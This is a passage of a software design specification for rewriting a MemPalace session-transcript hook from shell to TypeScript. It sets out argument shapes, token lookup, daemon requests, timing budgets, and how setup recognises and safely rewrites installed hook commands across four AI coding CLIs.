---
id: "0247"
slug: mempalace-transcript-hook-typescript
status: implemented
complexity: standard
interaction-mode: MINIMAL
related-issue: 1329
version: 2.2.0
---

# MemPalace transcript hook in TypeScript

*Sub-spec C3 of the `large`-tier ticket #1231, row C3 of the architect
decomposition
(<https://github.com/crewrig/crewrig/issues/1231#issuecomment-5857477069>).
Parent spec: `specs/0215-shell-to-typescript-migration.md` (requirement 24),
under the release-branch regime of
`specs/0215-shell-to-typescript-migration.md` (requirements 27–38):
this spec-PR and its implementation PR target `release/1231-ts-migration`, and
"shipped" means merged there, not reached `main`. Discharges parent
requirements 9, 14, 15, 17, 19 and 23 for `hooks/mempalace-transcript.sh` and
the four `hooks/*-transcript-hooks.json` manifests. Depends on sub-spec C1,
`specs/0243-usage-capture-hooks-typescript.md`, whose
per-CLI command-line module, hook descriptor and installed-command rewrite it
reuses rather than rebuilds; on sub-spec A2,
`specs/0240-runtime-foundations-shared-ts-modules.md`
(module layout, `windows-latest` job template, timing harness,
missing-dependency primitive); and on sub-spec B,
`specs/0237-windows-hook-cli-matrix.md` (rows 37–37d of `docs/cli-matrix.md`).
It inherits the behavioural contracts of `specs/0074` (quiet success logging),
`specs/0116-antigravity-transcript-activation.md`, `specs/0161` (harness
injection classification), `specs/0164` (daemon write path) and `specs/0167`
(injectable token path), and preserves them except for the deviations listed in
requirement 30. Line references are to `release/1231-ts-migration` at
`3b1cf1c8`, after row C2 (#1480) and the preparatory pull request of
requirement 32 (#1483). The table below maps every anchor that C2 moved.
Requirement 32 re-anchors `scripts/tests/test-mempalace-transcript-hook.sh`,
which #1483 rewrote. A reference elsewhere resolves at `3b1cf1c8` exactly as
it did at `fe0294ce`, because neither change touched the file it names:
`hooks/mempalace-transcript.sh`,
`scripts/lib/usage-store/mcp.js`, `scripts/lib/hook-command.ts`,
`scripts/lib/tls-delegation.sh`, and the `common.sh` lines `:1113`, `:1119`,
`:1502-1506` and `:2053-2071`.*

| Requirement | Anchor at `fe0294ce` | Anchor at `3b1cf1c8` |
|---|---|---|
| 21 | `scripts/setup-claude-interactive.sh:465-467` (install step) | `:473-474` (the copy declared at `:455-457`) |
| 21 | `scripts/setup-gemini-interactive.sh:418-420` | `:426-427` (declared at `:411-413`) |
| 21 | `scripts/setup-copilot-interactive.sh:409-411` | `:415-416` (declared at `:404-405`) |
| 21, 25 | `scripts/lib/common.sh:2369-2371`, `:2369` | `:2447-2448`, inside `deploy_antigravity_transcript_hooks` (`:2436`) |
| 23 | `scripts/lib/usage-capture-optin.sh:226` (`sr_merge`) | `:256`, which since C2 also chooses `sr_strip_sparing_guard` (`:243`) when the manifest carries no guard |
| 23(b) | `scripts/lib/usage-capture-optin.sh:874` (`merge_session_recording_hooks`) | `:906`; Copilot CLI's full replace is the `copilot)` program at `:928-931` (its comment at `:926-927`), which since C2 also carries the installed guard handlers over |
| 23(c) | `scripts/lib/common.sh:2356`, the shallow merge at `:2435` | `:2436`, the shallow merge at `:2508` |
| 23 | `scripts/setup-claude-interactive.sh:468-471` (`env` consent) | `:476-479` |
| 24 | `scripts/lib/usage-capture-optin.sh:206-213` (`sr_is_own`) | `sr_is_transcript` `:211-218`, `sr_is_guard` `:224-231`, `sr_is_own` `:233` |
| 24 | `scripts/setup-gemini-interactive.sh:421-424` | `:429-431` |
| 24 | `scripts/setup-copilot-interactive.sh:413-416` | `:419-421` |
| 24 | `scripts/setup-antigravity-interactive.sh:452-455` | `:459-461` |

## Intent

A user who turned on session recording keeps getting the same transcript
entries in MemPalace from Claude Code, Gemini CLI, Copilot CLI and Antigravity
CLI, on Windows as well as on macOS and Linux, and the hook that writes them no
longer needs a POSIX shell or its utilities. Each CLI runs a command line its own
interpreter on Windows can parse, and no command line carries an environment
assignment that interpreter cannot read. A hook firing that records nothing
costs a stated, small amount of time. The hook never fails the user's turn,
never shows the user's prompt or the daemon credential on a process argument
list, and on Antigravity CLI always answers with an empty JSON object. A
machine that already records sessions is brought to the new form the next time
the user runs setup, exactly as a machine with usage capture is, without
touching any hook the user or another part of the framework owns.

## Requirements

1. **TypeScript entry point.** `hooks/mempalace-transcript.ts` SHALL replace
   the behaviour of `hooks/mempalace-transcript.sh`, runnable as a direct
   `node` command line with no dispatcher and no intermediate CrewRig entry
   point (parent requirements 1 and 15), at the path of its shell predecessor
   with `.sh` changed to `.ts` (parent requirement 9, spec 0240
   requirement 11), and written to the TypeScript conventions of parent
   requirement 2. Its entry file SHALL take the form spec 0243 requirement 5
   fixes for a hook entry (no module syntax, the process's `warning` listeners
   removed before anything else is loaded), so that no warning Node.js prints
   reaches standard output or standard error on any Node.js 24 release, with
   no flag and no environment variable on the command line. Every other module
   the hook loads SHALL live under `scripts/lib/` (spec 0240 requirement 11).

2. **Forwarding shim.** `hooks/mempalace-transcript.sh`
   SHALL remain as a forwarding shim. When the toolchain can run the
   TypeScript entry point, the shim SHALL hand it the arguments and standard
   input it received, and SHALL pass on the entry's exit status, standard
   output and standard error unchanged. It SHALL stay on the ratchet
   allowlist without adding an entry (parent requirements 9 and 10). Before
   it forwards, the shim SHALL check two things in the shell, as
   `hooks/worktree-git-guard.sh` does under spec 0248 requirement 13, and
   these two checks are the only work it does besides forwarding.
   (a) When `node` is missing from the search path, the shim SHALL write the
   single line `mempalace-transcript: node required` to standard error and
   exit zero. This is the treatment the shell gives a missing `jq` or `curl`
   (`hooks/mempalace-transcript.sh:88-89`).
   (b) When `node` is present, the shim SHALL run the floor guard of spec 0240
   requirement 1 first, without forwarding standard input to it. Below
   Node.js 24 the guard prints its own diagnostic and exits non-zero, and the
   shim SHALL then exit zero without running the entry point.
   On both paths, the shim SHALL write the acknowledgement of requirement 5
   exactly when requirement 3 would put the hook in Antigravity mode, or would
   end it with a first argument `antigravity-cli`. That is when the first
   argument is non-empty and is none of `claude-code`, `gemini-cli` and
   `copilot-cli`. Otherwise it SHALL write nothing to standard output. Both
   exits are zero so that requirements 5 and 6 hold when the hook cannot
   start.

3. **Invocation shapes.** The hook SHALL accept exactly these argument shapes:
   (a) no argument — the legacy form the Claude Code, Gemini CLI and Copilot
   CLI registrations use today (`hooks/claude-transcript-hooks.json`,
   `hooks/gemini-transcript-hooks.json`, `hooks/copilot-transcript-hooks.json`),
   and also an empty first argument, with any further argument ignored, which
   the shell treats as no argument (`hooks/mempalace-transcript.sh:47-56`);
   (b) a non-empty first argument that is not a CLI identifier of item (c) —
   the legacy Antigravity form, the argument being the lifecycle event name and
   any further argument ignored, as the shell ignores it
   (`hooks/mempalace-transcript.sh:47`); (c) the direct form, whose first
   argument is the CLI identifier `claude-code`, `gemini-cli` or `copilot-cli`
   with no further argument, or `antigravity-cli` followed by exactly one event
   name. The hook is in **Antigravity mode** in shape (b) and in shape (c) with
   `antigravity-cli`, and the event argument then plays the role `$1` plays in
   the shell (`hooks/mempalace-transcript.sh:42-57`). The only shapes outside
   (a) to (c) are a CLI identifier followed by the wrong number of arguments.
   Such a run SHALL end under requirement 6 with one line on standard error
   naming the accepted shapes, no request sent and no process spawned, and
   SHALL write the acknowledgement of requirement 5 when its first argument is
   `antigravity-cli`, and nothing to standard output otherwise.

4. **Enablement.** In shapes (a) and (b) the hook SHALL record only when
   `MEMPALACE_TRANSCRIPT_ENABLED` equals `1`, as today
   (`hooks/mempalace-transcript.sh:75-78`). In shape (c) the registration
   itself is the user's consent, because setup writes the direct form only
   after the opt-in or in place of a legacy command whose enablement it has
   established (requirement 23), and no direct form can carry an environment assignment on
   Windows (row 37c of `docs/cli-matrix.md`, `CommandNotFoundException`): the
   hook SHALL record unless `MEMPALACE_TRANSCRIPT_ENABLED` is set to a
   non-empty value other than `1`, which keeps that variable usable as a
   kill-switch (decision Q1). A disabled run SHALL exit zero,
   write nothing to standard error, send no request, spawn no process and need
   not read its standard input.

5. **Antigravity acknowledgement.** In Antigravity mode the hook SHALL write
   exactly `{}` followed by one line feed to standard output on every path —
   disabled, malformed payload, nothing to record, a failed persistence, the
   missing-dependency path of requirement 18 — and nothing else to standard
   output (spec 0116 requirement 10, `hooks/mempalace-transcript.sh:49-73`).
   Outside Antigravity mode it SHALL write nothing to standard output (spec
   0116 requirement 11).

6. **Exit status.** The hook SHALL exit with status zero on every path except
   the one of requirement 18, as its own header states it does
   (`hooks/mempalace-transcript.sh:32-34`). This includes a payload that is
   not JSON and a transcript whose last lines do not all parse, which the shell
   ends with `jq`'s status 5 under `set -euo pipefail`
   (`hooks/mempalace-transcript.sh:40`, `:99`, `:206`; reproduced on the
   release branch) — a deviation of requirement 30.

7. **Cheap guard before any work (parent requirement 15).** Using the Node.js
   standard library alone, and before it loads the module graph that builds
   and sends a record, the entry module SHALL decide the argument shape and the
   enablement of requirement 4, read the whole payload, parse it, and exit when
   the payload's `hook_event_name` is `PostToolUse`
   (`hooks/mempalace-transcript.sh:134-139`) — with no request sent and no
   process spawned. It SHALL load the rest of its module graph through a lazy
   `import()` only otherwise. A payload that does not parse as a JSON object
   SHALL end the run with nothing recorded and nothing written to standard
   error.

8. **Reading payload fields.** Wherever the shell reads a field with a `jq`
   alternative chain (`.a // .b // empty`), the hook SHALL select the first
   candidate whose value is neither absent, `null` nor `false`, as `jq`'s `//`
   does, and SHALL then use it when it is a non-empty string, or a number
   rendered in its JSON decimal form; any other selected value (an empty
   string, an object, an array, `true`) SHALL count as absent. Where the shell
   also tests the text against the literal `null`
   (`hooks/mempalace-transcript.sh:182`, `:193`, `:224`, `:236`), the hook
   SHALL do the same.

9. **Session, project and room.** The hook SHALL derive, exactly as
   `hooks/mempalace-transcript.sh:94-126` does: the session identifier — in
   Antigravity mode `conversationId`, otherwise the first non-empty of
   `GEMINI_SESSION_ID`, `CLAUDE_SESSION_ID`, `COPILOT_SESSION_ID`, the payload's
   `session_id // sessionId`, then `unknown`; the project directory — in
   Antigravity mode `workspacePaths[0]`, otherwise the first non-empty of
   `GEMINI_PROJECT_DIR`, `CLAUDE_PROJECT_DIR`, `COPILOT_PROJECT_DIR`, the
   payload's `workspace_dir // workspace // project_dir // projectDir // cwd`,
   then in both modes the top level of the Git repository containing the
   hook's working directory, then that working directory; the project name as
   the last component of that directory, read with both separators on
   Windows; and the room as `<project name>-<local date YYYY-MM-DD>-<first 8
   characters of the session identifier>`. The Git top level SHALL be obtained
   from Git itself (issue #92), which parent requirement 23 permits.

10. **Classification.** The event SHALL be the payload's `hook_event_name`,
    else the Antigravity event argument (`hooks/mempalace-transcript.sh:129-132`).
    The hook SHALL build at most one entry, with the entry type and content
    template of `hooks/mempalace-transcript.sh:161-240` and the same
    precedence, including its two unguarded overrides: a non-empty `prompt`
    replaces an Antigravity entry (`:180-190`), and a `SessionStart` or
    `SessionEnd` event replaces any entry (`:215-220`). A `Stop` event whose
    summary (requirement 11) is empty SHALL build no entry of its own, where the
    shell sent the constant `[AGENT] Session turn completed`; the classification
    SHALL then go on to the payload's `user_input` and `model_response`, as for
    an event with no entry. The harness-injection
    test SHALL accept and reject the same texts as `_is_harness_injection`
    (`:148-159`): its nine literal substrings, and its extended regular
    expression applied to each line. When no entry results, the run SHALL end
    with nothing sent and nothing written to standard error. Model responses
    SHALL be cut to their first 2000 characters (`:239`).

11. **Stop summary.** For a `Stop` entry, when `transcript_path //
    transcriptPath` names an existing file, the summary SHALL be built as
    `hooks/mempalace-transcript.sh:205-207` builds it: from the last 20 lines of
    the file, the records whose `type` is `PLANNER_RESPONSE`,
    `ASSISTANT_RESPONSE` or `RESPONSE`; from each, `content`, else each
    `tool_calls[].name`; the last 5 resulting lines, each followed by one space;
    at most the first 500 bytes. A selected number SHALL be rendered in its JSON
    decimal form, as requirement 8 renders it; a line that does not parse as
    JSON, and a selected object, array or boolean, SHALL be skipped. On Claude Code the
    summary is always empty, because its transcript records have the type `assistant`,
    which is not in the list above: a `Stop` event there records nothing. The run SHALL stay
    within the budget of requirement 19(c) for a 50 MB transcript.

12. **Content bound.** The content sent SHALL be at most 4000 bytes of UTF-8
    (`hooks/mempalace-transcript.sh:246`), and every cut this spec states in
    bytes — this one and the 500 bytes of requirement 11 — SHALL fall on a
    character boundary, never inside a multi-byte character.

13. **One request to the shared daemon.** The hook SHALL send one JSON-RPC 2.0
    `tools/call` request with `id` 1 for `mempalace_add_drawer` with the
    arguments `wing: "transcripts"`, the room, the content and
    `added_by: "transcript-hook"` (`hooks/mempalace-transcript.sh:286-303`), as
    an HTTP `POST` to `http://<host>:<port>/mcp` with a JSON content type and a
    bearer `Authorization` header, bounded to 5 seconds for the whole exchange
    (`:322`, issue #90). Host and port SHALL be `MEMPALACE_MCP_HOST` and
    `MEMPALACE_MCP_PORT`, defaulting to `127.0.0.1` and `41893`, read through
    the one definition the framework already has for them, so the hook and
    `scripts/lib/common.sh` (`MCP_DAEMON_HOST_DEFAULT`, `:1113`;
    `MCP_DAEMON_PORT_DEFAULT`, `:1119`; `mcp_daemon_url`, `:1502-1506`) cannot
    drift: `endpoint()` of `scripts/lib/usage-store/mcp.js`, typed by
    `scripts/lib/usage-store/mcp.d.ts` (decision Q3). The hook SHALL send its
    own request, and SHALL NOT use that module's `call()`. Neither the token
    nor the content SHALL appear on the argument list of any process.

14. **Token.** The token file SHALL be chosen by the first of these rules
    that applies, and the choice SHALL be final — a chosen file that does not
    exist is reported, never replaced by a later rule
    (`hooks/mempalace-transcript.sh:265-281`): (a) when
    `MEMPALACE_DAEMON_TOKEN_FILE` is non-empty, the file it names (spec 0167);
    (b) otherwise, when `TOKEN_PATH_MOCK` is non-empty, the file it names;
    (c) otherwise the token path of `mcp_token_path`
    (`scripts/lib/common.sh:2053-2071`) — the palace path from
    `MEMPALACE_PALACE_PATH` or `<home>/.mempalace/palace`, made physical, its
    SHA-256 hex digest cut to 24 characters, under
    `<home>/.mempalace/server/` — through the same single definition as
    requirement 13: `tokenPath()` of `scripts/lib/usage-store/mcp.js`, in a
    variant that creates no directory, since `tokenPath()` creates the palace's
    parent (`scripts/lib/usage-store/mcp.js:110`), and that the existing
    function and the variant share (decision Q3); and, only under (c) and only
    when that file does not exist, the first `<home>/.mempalace/server/*/token`
    in byte order of the directory name
    (`hooks/mempalace-transcript.sh:270-275`). The physical palace path SHALL be
    resolved as `tokenPath()` resolves it, with one difference for a missing
    parent: an existing palace directory gives its real path; otherwise an
    existing parent gives the parent's real path joined with the palace's last
    component; otherwise the parent as given, joined the same way — the
    fallback `tokenPath()` already takes when the parent cannot be resolved.
    Where the key so computed differs from the daemon's, rule (c)'s wildcard
    still finds the token whenever exactly one server directory holds one. Its content SHALL have every
    whitespace character removed (`:282`). A token file that is absent SHALL
    give `DAEMON_UNREACHABLE: token file not found at <path>` (`:278-281`) and
    one that is empty after removal SHALL give a `DAEMON_UNREACHABLE` line saying
    so, both as status 4 of requirement 15. Resolving the token SHALL create no
    file and no directory.

15. **Outcome and logging.** The hook SHALL classify the outcome as
    `hooks/mempalace-transcript.sh:242-359` does, with the same status codes:
    (a) a 2xx response whose body parses as JSON, carries no `error.message`
    and no `result.isError` equal to `true` — success, and, unless
    `MEMPALACE_TRANSCRIPT_QUIET` equals `1`, the line
    `mempalace-transcript: persisted <entry type> to transcripts/<room>`
    (spec 0074); (b) an `error.message` — `ADD_FAILED: <message>`, status 3;
    (c) `result.isError` equal to `true` — `ADD_FAILED: <result.content[0].text>`,
    status 3; (d) a token failure of requirement 14, a connection failure, the
    5-second bound, a non-2xx status or a body that is not JSON —
    `DAEMON_UNREACHABLE: <host>:<port> — <reason>`, status 4. On (b) to (d) the
    hook SHALL write the diagnostic line, then
    `mempalace-transcript: FAILED to persist <entry type> (rc=<status>):` and one space,
    whatever `MEMPALACE_TRANSCRIPT_QUIET` says (spec 0074 requirement 3). All of
    these lines go to standard error, and the status is the one inside the
    `rc=` field, never the process exit status (requirement 6).

16. **Trust file reader.** A module `scripts/lib/tls-env.ts` SHALL read
    `<home>/.crewrig/tls-env.sh` without executing it and without spawning a
    shell, and SHALL accept exactly the format
    `scripts/lib/tls-delegation.sh:116-130` writes: comment lines starting with
    `#`, blank lines, and lines `export NAME=VALUE` where `NAME` matches
    `[A-Za-z_][A-Za-z0-9_]*` and `VALUE` is a value Bash's `printf %q` produces
    (a word with backslash escapes, a `$'…'` string, or `''`), with LF or CRLF
    line endings (parent requirement 22). An absent file SHALL yield nothing. A
    file with any other line SHALL yield nothing, and the hook SHALL write one
    line to standard error naming the file and the first such line number, then
    continue. The hook SHALL apply what the reader yields to the environment of
    every process it spawns, as the shell's `.` did
    (`hooks/mempalace-transcript.sh:80-85`); the hook's own request is plain
    HTTP to the daemon, so no value read changes it. This module is the
    cross-step contract with row F1 (#1335): F1 either keeps this format or
    replaces it, migrates the installed files on the next setup run (parent
    requirement 15) and changes this reader in the same pull request.
    (Decision Q4.)

17. **Standard library and Git only.** The hook SHALL import no third-party
    package (parent requirement 6, spec 0240 requirement 16) and SHALL spawn no
    process other than Git (parent requirement 23).

18. **Missing-dependency diagnostic.** Should a package a later change adds
    become unresolvable when the hook fires, and the failure reach the entry
    module as the `MissingDependencyError` of spec 0240 requirement 7, the hook
    SHALL write that diagnostic to standard error, still write the
    acknowledgement of requirement 5 in Antigravity mode, exit with status 1 and
    never status 2, and show no unhandled module-resolution error. While
    requirement 17 holds this path is unreachable. The change that makes it
    reachable SHALL carry, for every event this hook is wired to, the duties
    spec 0243 requirement 38 places on the change that makes the
    usage-capture path reachable.

19. **Budgets (parent requirement 15).** Each budget is
    an upper bound on wall-clock time from process start to exit, Node.js
    start-up included, measured over 10 consecutive runs on `windows-latest`
    by the harness of spec 0240 requirement 13. Initial values, which the rule
    below may only lower: (a) direct form, `PostToolUse` payload: 750 ms;
    (b) shape (a) with `MEMPALACE_TRANSCRIPT_ENABLED` unset: 750 ms;
    (c) direct form, `Stop` payload naming a 50 MB transcript, persisted to a
    stub daemon on the loopback interface: 2000 ms; (d) direct form,
    `UserPromptSubmit` payload, nothing listening on the daemon port:
    2000 ms. After the first green run of each job, the implementation PR
    SHALL replace a budget with `max(3 x the largest observed run, 300 ms)`,
    rounded up to the next 50 ms, when that value is lower. It SHALL state
    each budget in the workflow next to its script. A run that exceeds a
    budget SHALL fail its job, naming the script, the case, the budget and the
    measured time. The harness names the case through a new optional
    `--case <label>` option of `scripts/check-timing-budget.ts`, whose label
    its failure line prints (today's line, `:183`, names the script, the
    budget, the measured time and the run index only). Without the option, the harness's arguments,
    output and exit codes stay as they are. The option is covered in
    `scripts/tests/check-timing-budget.test.ts`. A daemon that accepts the
    connection and never answers is bounded by requirement 13, not budgeted.

20. **Per-CLI command line.** The command line each CLI receives SHALL come
    from the shared module of spec 0243 requirement 16
    (`scripts/lib/hook-command.ts`) through a hook descriptor registered for
    this hook, in the forms that requirement and spec 0243
    requirements 32 to 34 fix: `node "<abs>/hooks/mempalace-transcript.ts"
    <cli-id>` for Claude Code on every platform and for every CLI on macOS and
    Linux; the same text with the absolute path spelled out, no
    `NAME=value` prefix and, for Copilot CLI, under the `command` key, for
    Gemini CLI and Copilot CLI on Windows; and, for Antigravity CLI's hooks
    surface on Windows, the guarded form
    `set NoDefaultCurrentDirectoryInExePath=1&& node <abs>/hooks/mempalace-transcript.ts antigravity-cli Stop`
    with the path unquoted, produced only while the hooks entry of the
    measured-surface constant is in state (e) of spec 0243
    requirement 32, as it is on the release branch
    (`scripts/lib/hook-command.ts:118-142`), and otherwise refused with that
    requirement's diagnostic and nothing written. A checkout path that spec
    0243 requirement 17 refuses for the target interpreter — whitespace among
    others for `cmd.exe` — SHALL be refused the same way, and the refusal
    recorded as a parity gap (requirement 33).

21. **Wired by in-repo absolute path.** Setup SHALL wire the hook by the
    absolute physical path of `hooks/mempalace-transcript.ts` in the checkout
    that runs setup, and SHALL NOT install any copy of it under a CLI's own
    directory, because parent requirement 3 runs every migrated script from
    inside a cloned repository. This supersedes, for this hook, the install
    step of `scripts/setup-claude-interactive.sh:465-467`,
    `scripts/setup-gemini-interactive.sh:418-420`,
    `scripts/setup-copilot-interactive.sh:409-411` and
    `scripts/lib/common.sh:2369-2371`, and spec 0116 requirement 13 and spec
    0169 requirement 1 (see *Open questions*). The disclosure before enabling
    SHALL say that recording depends on the checkout staying at that path and
    that re-running setup repairs it, as row 8c of `docs/cli-matrix.md` says for
    usage capture, and setup SHALL warn when that checkout is a linked worktree,
    as it already does for the worktree git guard (`warn_if_linked_worktree`).

22. **Manifests.** The `crewrig-mempalace-transcript` entries of
    `hooks/antigravity-transcript-hooks.json` and the transcript entries of the
    three other `hooks/*-transcript-hooks.json` SHALL carry the direct form of
    requirement 20, with no environment assignment, keeping the path tokens they
    carry today (`$CLAUDE_PROJECT_DIR`, `${GEMINI_PROJECT_DIR}`,
    `${COPILOT_PROJECT_DIR:-$PWD}`, the relative `hooks/` of Antigravity CLI),
    which setup always replaces with the absolute path, so no installed command
    line carries a token row 37c records as unusable. Events, selectors, entry
    names and the Antigravity `timeout` SHALL be unchanged. The worktree git
    guard entries in the same files belong to row C2 (#1328) and SHALL be left
    byte-identical.

23. **Rewrite on the next setup run.** On every run of the four
    `scripts/setup-*-interactive.sh` with Node.js at or above the floor
    (requirement 27): when the user enables session recording, setup SHALL,
    on all four CLIs and by one rule, remove every transcript command of the
    classes `direct`, `legacy-enabled` and `legacy-unmarked` of requirement 24,
    leave every `foreign-prefix` command byte-identical, and then add the
    manifest's direct-form command on each manifest event that holds no
    transcript command after that removal. An event that held both an own
    command and a `foreign-prefix` one therefore ends with the operator's
    command alone, and the removal is reported. Worktree git guard commands are
    refreshed from the manifest as today. Every other entry stays where it is,
    with the one exception item (c) states for the named hook Antigravity CLI
    reserves to the framework. Applying this rule changes today's per-CLI merge code
    only where it differs, each change acknowledged in requirement 29:
    (a) Claude Code and Gemini CLI keep `sr_merge`
    (`scripts/lib/usage-capture-optin.sh:226`) with its strip, whose add becomes
    conditional on the event holding no transcript command;
    (b) Copilot CLI, which today replaces the whole file with the manifest
    (`merge_session_recording_hooks`, `scripts/lib/usage-capture-optin.sh:874`),
    SHALL take the same `sr_merge` as Gemini CLI, so operator entries in its
    user-level hooks file survive instead of being dropped, and the file's
    top-level keys other than `hooks` keep their value when present and take
    the manifest's when absent. When the file keeps `"disableAllHooks": true`,
    which today's full replace overwrote with the manifest's `false`
    (`hooks/copilot-transcript-hooks.json:3`), setup SHALL keep it and SHALL
    report that every hook in that file, session recording included, will not
    fire until the operator sets it to `false`; it SHALL NOT report recording
    as active;
    (c) Antigravity CLI, whose `deploy_antigravity_transcript_hooks`
    (`scripts/lib/common.sh:2356`, the shallow merge at `:2435`) replaces the
    `crewrig-mempalace-transcript` named hook wholesale, SHALL apply the rule
    per event inside that named hook. On an event whose array holds a
    `foreign-prefix` command, setup SHALL remove the own transcript commands
    from that array, keep every other element byte-identical — the
    `foreign-prefix` ones included — and add nothing; this holds whether or not
    the manifest still registers that event. Every other event of the named
    hook SHALL take the manifest's as today: the manifest's direct form on an
    event the manifest registers, and the removal of an event it no longer
    registers, other elements of that event included, as the wholesale replace
    does today. The `crewrig-worktree-git-guard` named hook is refreshed from
    the manifest as today, and every other named hook stays byte-identical. On every run, before the session-recording question and whatever the
    answer will be, setup SHALL rewrite in place the transcript commands whose
    consent is already established, so that a decline or a cancel never
    starts recording that was not running: it SHALL rewrite a `direct`
    command (re-pointed under requirement 25) and a `legacy-enabled` command;
    it SHALL rewrite a `legacy-unmarked` command only on Claude Code and only
    when the same settings file holds `env.MEMPALACE_TRANSCRIPT_ENABLED` equal
    to `"1"` (`scripts/setup-claude-interactive.sh:476-479`); and it SHALL
    leave every other `legacy-unmarked` command unchanged and report it as
    disabled and not upgraded — a consent that lives only in the user's shell
    environment cannot be established by setup. This is the order the setups
    already follow for the worktree git guard, whose `guard_rewrite_installed`
    runs before the question (`scripts/setup-claude-interactive.sh:446`). When
    the user then declines or cancels, that rewrite is the only change setup
    makes to transcript commands. When the user enables, the enable rule of
    this requirement then applies to the configuration the rewrite left. Every
    rewrite SHALL keep the command's event, selector, key order, every other
    key and every other entry exactly as they were. Setup SHALL report, by
    name and count, the commands it wrote or rewrote and those it left, with
    the reason.

24. **Recognition by content.** A registered
    command is a transcript command when its whole shape matches, or when
    the out-of-signature rule below reaches it. That shape is: an optional prefix of `NAME=value`
    words, an optional `env`, an optional `bash`, `sh` or `node`, and a
    script path ending in `/mempalace-transcript.sh` or
    `/mempalace-transcript.ts`, quoted or not. In that prefix, a value, and
    the directory part before `env` or before the interpreter, are any run of
    non-whitespace characters. An unquoted script path is any run of
    characters other than whitespace and quotes. A quoted one is any run of
    characters other than its own quote. After the path comes an argument
    list in one of the four forms setup has ever written, its words separated
    by whitespace and trailing whitespace allowed: (i) no argument; (ii)
    exactly one word of ASCII letters that is not a CLI identifier, the
    legacy Antigravity event; (iii) exactly one of `claude-code`,
    `gemini-cli` or `copilot-cli`; (iv) `antigravity-cli` followed by exactly
    one word of ASCII letters. Throughout this grammar, whitespace includes
    the line feed and the carriage return. For the Antigravity CLI descriptor
    only, the guarded prefix of spec 0243 requirement 34 may stand
    in place of that prefix. In the classes below, "shape (a) or (b)" means
    forms (i) and (ii), and "shape (c)" means forms (iii) and (iv). This
    recognition grammar is narrower than the runtime acceptance of
    requirement 3, which stays as written. An empty first argument, further
    arguments after a legacy event, and a CLI identifier followed by the
    wrong number of arguments are shapes the hook accepts or ends when it
    runs. They are never transcript commands, because a command that names a
    script called `mempalace-transcript.*` with other arguments is not one
    (last sentence of this requirement).

    **Shell-safety rule.** A command whose whole shape matches passes this
    rule when all three of the following hold, and fails it otherwise:
    (1) the command holds no line feed (U+000A), no carriage return
    (U+000D), no `;`, no backquote, and not the two characters `$(` in
    sequence. This applies to the guarded form too, whose fixed prefix holds
    none of them;
    (2) unless it carries the guarded prefix, its script path, quotes
    removed, holds none of `;`, `&`, `|`, `<`, `>`, `(`, `)`, the backquote
    and the backslash, and not the two characters `$(` in sequence. A `$`
    followed by anything else is allowed there, as in
    `"$CLAUDE_PROJECT_DIR/hooks/mempalace-transcript.sh"`;
    (3) unless it carries the guarded prefix, its whole prefix reads, in
    order: optional spaces or horizontal tabs; zero or more words `NAME=value`,
    each followed by one or more spaces or horizontal tabs, where `NAME` is
    an ASCII letter or underscore followed by ASCII letters, digits or
    underscores; an optional `env`, followed by one or more spaces or
    horizontal tabs; and an optional `bash`, `sh` or `node`, followed by one
    or more spaces or horizontal tabs. `env` and the interpreter may each be
    preceded by a directory part ending in `/`. Every value and every
    directory part SHALL consist only of safe characters. A safe character is
    any character other than whitespace, `;`, `&`, `|`, `<`, `>`, `(`, `)`,
    `$`, the backquote, the backslash, `"`, `'`, `*`, `?`, `[`, `]`, `{`,
    `}`, `#` and `~`. A command carrying the guarded prefix is exempt from (2)
    and (3). That prefix is a fixed string the framework writes, its `&&`
    included. The path grammar of the guarded form, from spec 0243
    requirement 34, already excludes whitespace, quotes, the backslash, `&`,
    `|`, `<`, `>`, `^`, `%`, parentheses, `$` and the backquote. The
    arguments need no
    character test beyond (1), because the grammar admits only ASCII letters
    and whitespace there. PR B implements this rule as `shellSafety`
    (`scripts/lib/transcript-recognition.ts:90-123`), and as `sr_tr_safety`
    with the whole-command test of `sr_transcript_class_of`
    (`scripts/lib/usage-capture-optin.sh:235-241`, `:272-279`), with the same
    character sets.

    **Out-of-signature rule.** A registered command whose whole shape does
    not match is still a transcript command, always of class
    `foreign-prefix`, when both of the following hold of its text. When the
    command starts with the guarded prefix
    `set NoDefaultCurrentDirectoryInExePath=1&&` and its trailing space, that prefix is removed
    first, because its `&&` is the framework's own and is not counted as
    syntax.
    (A) It holds at least one of `;`, `&`, `|`, `<`, `>`, `(`, `)`, the
    backquote, a line feed or a carriage return, or the two characters `$(`
    in sequence. A `$` followed by anything else, a quote, a glob or brace
    character, `#` and `~` do not count here.
    (B) It holds `/mempalace-transcript.sh` or `/mempalace-transcript.ts`
    immediately followed by the end of the command, whitespace, a quote, or
    one of `;`, `&`, `|`, `<`, `>`, `(`, `)` and the backquote. This means
    that it names the hook script as a whole path word.
    Such a command can chain, substitute or redirect around a run of the
    hook, as in `bash /opt/prep.sh && bash /repo/hooks/mempalace-transcript.sh`.
    It can also merely name the script, as in
    `cat /x/hooks/mempalace-transcript.sh | wc`. The rule does not tell the
    two apart, so the second also blocks the add on its event and is
    reported. That is the accepted cost of the owner's ruling of 2026-10-07.
    A name with no `/` before it, as in `echo mempalace-transcript.sh; ls`,
    and a longer file name, as in `/x/hooks/mempalace-transcript.sh.bak`,
    fail (B). PR B implements this rule as the last step of
    `classifyTranscript` (`SHELL_SYNTAX` and `SCRIPT_MENTION`,
    `scripts/lib/transcript-recognition.ts:99-102`, `:150-156`) and as
    `sr_tr_shaped_unsafe` (`scripts/lib/usage-capture-optin.sh:263-266`).

    Every transcript command SHALL fall in exactly one class, decided from
    the command text alone, the shell-safety rule first:
    (a) `foreign-prefix` — it is a transcript command only under the
    out-of-signature rule; or it fails the shell-safety rule, whatever its
    argument form and whatever names its prefix assigns; or its prefix
    carries an assignment to a name other than
    `MEMPALACE_TRANSCRIPT_ENABLED` and `MEMPALACE_PYTHON`; or it has the
    direct shape (c) and carries any `NAME=value` prefix;
    (b) `direct` — shape (c) with no prefix, or with the guarded prefix only;
    (c) `legacy-enabled` — shape (a) or (b) whose prefix is made of
    `MEMPALACE_TRANSCRIPT_ENABLED=1` and at most one
    `MEMPALACE_PYTHON=<non-blank word>`. This is the prefix setup writes today
    (`scripts/setup-gemini-interactive.sh:429-431`,
    `scripts/setup-copilot-interactive.sh:419-421`,
    `scripts/setup-antigravity-interactive.sh:459-461`);
    (d) `legacy-unmarked` — shape (a) or (b) with no prefix, or with a prefix
    made only of those two names in which `MEMPALACE_TRANSCRIPT_ENABLED` is
    absent or not `1`. Classes (b) to (d) apply only to a command whose
